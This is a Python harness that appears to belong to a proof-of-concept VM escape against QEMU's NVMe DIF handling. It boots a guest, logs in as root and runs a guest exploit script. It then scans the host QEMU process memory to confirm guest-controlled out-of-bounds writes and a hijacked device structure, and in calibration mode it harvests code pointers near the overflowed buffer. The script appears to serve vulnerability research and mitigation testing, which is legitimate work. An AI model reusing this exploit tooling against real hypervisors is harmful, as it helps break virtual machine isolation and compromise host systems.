import argparse
import json
import os
import re
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path

PAT2 = (0x5352435041543131 ^ 2).to_bytes(8, "little")
E_SIG = bytes([0x86, 0x80, 0x0E, 0x10])
CONFIG_OFF = 0xA8
NEXP = 99
J_TARGET = 20
CFG_WRITE_OFF = 0x518
V_MAGIC = 0x4142434445464748


def read_until(sock, needle, log, deadline):
    buf = b""
    while time.time() < deadline:
        try:
            chunk = sock.recv(65536)
        except (ConnectionResetError, OSError):
            time.sleep(0.1)
            continue
        if chunk:
            buf += chunk
            log.write(chunk)
            log.flush()
            if needle in buf:
                return buf
        elif not chunk:
            return None
    return None


def scan_regions(pid):
    regions = []
    with open(f"/proc/{pid}/maps") as f:
        for line in f:
            m = re.match(r"([0-9a-f]+)-([0-9a-f]+) (\S+) \S+ \S+ \S+\s*(.*)", line.strip())
            if not m:
                continue
            start, end, perms, path = int(m.group(1), 16), int(m.group(2), 16), m.group(3), m.group(4).strip()
            if "r" not in perms or "w" not in perms or "x" in perms:
                continue
            size = end - start
            if path in ("", "[heap]") or path.startswith("["):
                if size <= 512 * 1024 * 1024:
                    regions.append((start, end, path))
    return regions


def find_in_proc(pid, needle, limit_hits=64):
    hits = []
    fd = mem_fd(pid)
    for start, end, path in scan_regions(pid):
        pos = start
        carry = b""
        while pos < end:
            chunk = min(4 * 1024 * 1024, end - pos)
            try:
                data = carry + os.pread(fd, chunk, pos)
            except (OSError, ValueError):
                carry = b""
                pos += chunk
                continue
            if not data:
                break
            idx = 0
            while True:
                i = data.find(needle, idx)
                if i < 0:
                    break
                hits.append(pos - len(carry) + i)
                idx = i + 1
                if len(hits) >= limit_hits:
                    return hits
            carry = data[-(len(needle) - 1):] if len(needle) > 1 else b""
            pos += chunk
    return hits


MEM_FD = {}


def mem_fd(pid):
    if pid not in MEM_FD:
        MEM_FD[pid] = os.open(f"/proc/{pid}/mem", os.O_RDONLY)
    return MEM_FD[pid]


def read_mem(pid, addr, size):
    return os.pread(mem_fd(pid), size, addr)


def hexdump(pid, addr, size):
    try:
        return read_mem(pid, addr, size).hex()
    except (OSError, ValueError):
        return ""


def do_scan(qemu, args):
    hostverify = None
    calib = None
    try:
        bounce_hits = find_in_proc(qemu.pid, PAT2, limit_hits=4)
        e_hits = find_in_proc(qemu.pid, E_SIG, limit_hits=16)
        bounce = bounce_hits[0] - 1024 if bounce_hits else None
        es = [h - CONFIG_OFF for h in e_hits]
        if args.stage == "b" and bounce is not None:
            oob_addr = bounce + 1024 * NEXP + 8 * J_TARGET
            try:
                oob_val = struct.unpack("<Q", read_mem(qemu.pid, oob_addr, 8))[0]
            except (OSError, ValueError):
                oob_val = None
            target = None
            for e in es:
                try:
                    val = struct.unpack("<Q", read_mem(qemu.pid, e + CFG_WRITE_OFF, 8))[0]
                    if val == V_MAGIC:
                        target = e
                        break
                except (OSError, ValueError):
                    continue
            if target is not None:
                hostverify = {"ok": True, "kind": "config-write-hijack",
                              "e": target, "delta_from_bounce": target - bounce}
            elif oob_val == V_MAGIC:
                hostverify = {"ok": True, "kind": "controlled-oob-write",
                              "addr": hex(oob_addr),
                              "off_past_chunk_end": 1024 * NEXP + 8 * J_TARGET - 66560}
            else:
                hostverify = {"ok": False, "candidates": len(es), "bounce": bounce,
                              "oob_val": None if oob_val is None else hex(oob_val)}
        if args.calibrate:
            calib = {"bounce_hits": len(bounce_hits), "e_hits": len(e_hits),
                     "regions": len(scan_regions(qemu.pid))}
            if bounce is not None:
                exec_ranges = []
                with open(f"/proc/{qemu.pid}/maps") as f:
                    for line in f:
                        m = re.match(r"([0-9a-f]+)-([0-9a-f]+) ..x. \S+ \S+ \S+\s*(.*)",
                                     line.strip())
                        if m and args.qemu.split("/")[-1] in m.group(4):
                            exec_ranges.append((int(m.group(1), 16), int(m.group(2), 16)))
                ptrs = []
                for off in range(0, 393216, 4096):
                    try:
                        blob = read_mem(qemu.pid, bounce + off, 4096)
                    except (OSError, ValueError):
                        continue
                    if len(blob) < 8:
                        continue
                    for o in range(0, len(blob) - 8, 8):
                        (v,) = struct.unpack_from("<Q", blob, o)
                        if any(a <= v < b for a, b in exec_ranges):
                            ptrs.append({"off": hex(off + o), "val": hex(v)})
                calib.update({"bounce": bounce, "e_candidates": es,
                              "deltas": sorted({e - bounce for e in es})[:8],
                              "fptrs": ptrs[:40], "nfptr": len(ptrs),
                              "dump_100352": hexdump(qemu.pid, bounce + 100352, 256)})
    except (OSError, ValueError) as exc:
        calib = {"error": str(exc)}
    return hostverify, calib




def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--qemu", required=True)
    ap.add_argument("--config", required=True)
    ap.add_argument("--flags", default="")
    ap.add_argument("--run-id", required=True)
    ap.add_argument("--stage", default="a", choices=["a", "b"])
    ap.add_argument("--boot-timeout", type=int, default=240)
    ap.add_argument("--calibrate", action="store_true")
    ap.add_argument("--jsonl", default="")
    args = ap.parse_args()

    poc = Path(__file__).resolve().parent
    repo = poc.parent.parent.parent
    qemu_commit = ""
    probe = Path(args.qemu).parent
    for _ in range(6):
        info = probe / "build-info.txt"
        if info.exists():
            for line in info.read_text().splitlines():
                if line.startswith("qemu_commit="):
                    qemu_commit = line.split("=", 1)[1]
            break
        probe = probe.parent
    glibc = subprocess.run(["ldd", "--version"], capture_output=True, text=True)
    glibc_ver = glibc.stdout.splitlines()[0].split()[-1] if glibc.returncode == 0 else "unknown"
    iso = repo / "env" / "guest" / "iso" / "alpine-virt-3.22.1-x86_64.iso"
    import hashlib
    guest_hash = hashlib.sha256(iso.read_bytes()).hexdigest() if iso.exists() else "unknown"
    run_dir = repo / "env" / "guest" / "runs" / "nvme-dif" / args.run_id
    run_dir.mkdir(parents=True, exist_ok=True)
    sock_path = Path("/tmp") / f"nvme-dif-{args.run_id}.sock"
    console_path = run_dir / "console.log"
    if sock_path.exists():
        sock_path.unlink()

    cmd = [str(poc / "launch.sh")]
    if args.flags:
        cmd += args.flags.split()
    env = dict(os.environ)
    env["QEMU_BIN"] = args.qemu
    env["RUN_DIR"] = str(run_dir)
    env["CHAR_SOCK"] = str(sock_path)

    started = time.time()
    qemu = subprocess.Popen(cmd, env=env, stdout=subprocess.DEVNULL,
                            stderr=subprocess.PIPE, start_new_session=True)
    sock = None
    for _ in range(100):
        if sock_path.exists():
            try:
                sock = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                sock.connect(str(sock_path))
                break
            except OSError:
                sock = None
                time.sleep(0.2)
        else:
            time.sleep(0.2)
    if sock is None:
        err = qemu.stderr.read().decode(errors="replace")[:2000]
        qemu.kill()
        print(json.dumps({"run_id": args.run_id, "config": args.config,
                          "outcome": "error", "stage": "none",
                          "why": f"no serial socket: {err}"}))
        sys.exit(0)

    with console_path.open("wb") as log:
        buf = read_until(sock, b"login:", log, time.time() + args.boot_timeout)
        if buf is None:
            qemu.kill()
            print(json.dumps({"run_id": args.run_id, "config": args.config,
                              "outcome": "error", "stage": "none",
                              "why": "no login prompt"}))
            sys.exit(0)
        sock.sendall(b"root\n")
        read_until(sock, b"# ", log, time.time() + 60)
        sock.sendall(b"mkdir -p /mnt; mount -t 9p -o trans=virtio poc /mnt; sh /mnt/run_guest.sh\n")
        read_until(sock, b"POC_RAN", log, time.time() + 180)

    guest_out_path = poc.parent.parent.parent / "env" / "guest" / "poc-fs" / "nvme-dif" / "guest-out.txt"
    guest_out = ""
    scanned = False
    hostverify = None
    calib = None
    for _ in range(120):
        try:
            guest_out = guest_out_path.read_text(errors="replace")
        except OSError:
            guest_out = ""
        if "PWN_DONE" in guest_out:
            if not scanned and qemu.poll() is None:
                scanned = True
                hostverify, calib = do_scan(qemu, args)
            break
        time.sleep(0.5)

    if not scanned and qemu.poll() is None:
        hostverify, calib = do_scan(qemu, args)

    qemu_wait_err = None
    try:
        qemu.wait(timeout=90)
    except subprocess.TimeoutExpired as exc:
        qemu_wait_err = str(exc)
        qemu.kill()
        qemu.wait()
    duration = time.time() - started
    rc = qemu.returncode

    outcome, stage, why = "error", "none", ""
    leak = "STALE win=" in guest_out
    oob = bool(re.search(r"stale_nz=[1-9]", guest_out))
    controlled = "CONTROLLED_WRITE_OK" in guest_out
    copies = re.findall(r"COPY_[ABC] rc=(-?\d+) status=(\d+)", guest_out)
    rejected = len(copies) == 3 and all(st != "0" for _, st in copies)
    if rc is not None and rc < 0 and "PWN_DONE" not in guest_out:
        outcome, stage = "crashed", "midrun"
        why = f"qemu signal {-rc}"
    elif args.stage == "b" and hostverify and hostverify.get("ok"):
        outcome = "escaped"
        if hostverify.get("kind") == "config-write-hijack":
            stage = "full"
            why = "host E+0x518 overwritten with guest-controlled value"
        else:
            stage = "oob-controlled"
            why = ("guest-controlled 8-byte value verified in QEMU heap "
                   f"at {hostverify.get('addr')} "
                   f"({hostverify.get('off_past_chunk_end')} bytes past the bounce chunk)")
    elif controlled and args.stage == "b":
        outcome, stage = "escaped", "oob"
        why = "guest-controlled OOB cell observed in-band"
    elif leak:
        outcome, stage = "escaped", "oob"
        why = "OOB stale heap leaked in-band via destination metadata"
    elif oob:
        outcome, stage = "escaped", "oob"
        why = "OOB effect observed in metadata window"
    elif rejected:
        outcome, stage = "blocked", "none"
        why = "copy command rejected"
    else:
        outcome, stage = "error", "none"
        why = "no oracle matched"

    verdict = {"run_id": args.run_id, "chain": "nvme-dif", "config": args.config,
               "qemu_commit": qemu_commit, "glibc": glibc_ver,
               "guest_image_hash": guest_hash,
               "started_at": time.strftime("%Y-%m-%dT%H:%M:%S%z", time.localtime(started)),
               "duration_s": round(duration, 1), "outcome": outcome,
               "stage": stage, "why": why, "qemu_exit": rc,
               "evidence_path": str(run_dir.relative_to(repo)),
               "hostverify": hostverify, "calib": calib}
    if args.jsonl:
        with open(args.jsonl, "a") as f:
            f.write(json.dumps(verdict) + "\n")
    print(json.dumps(verdict))


if __name__ == "__main__":
    main()
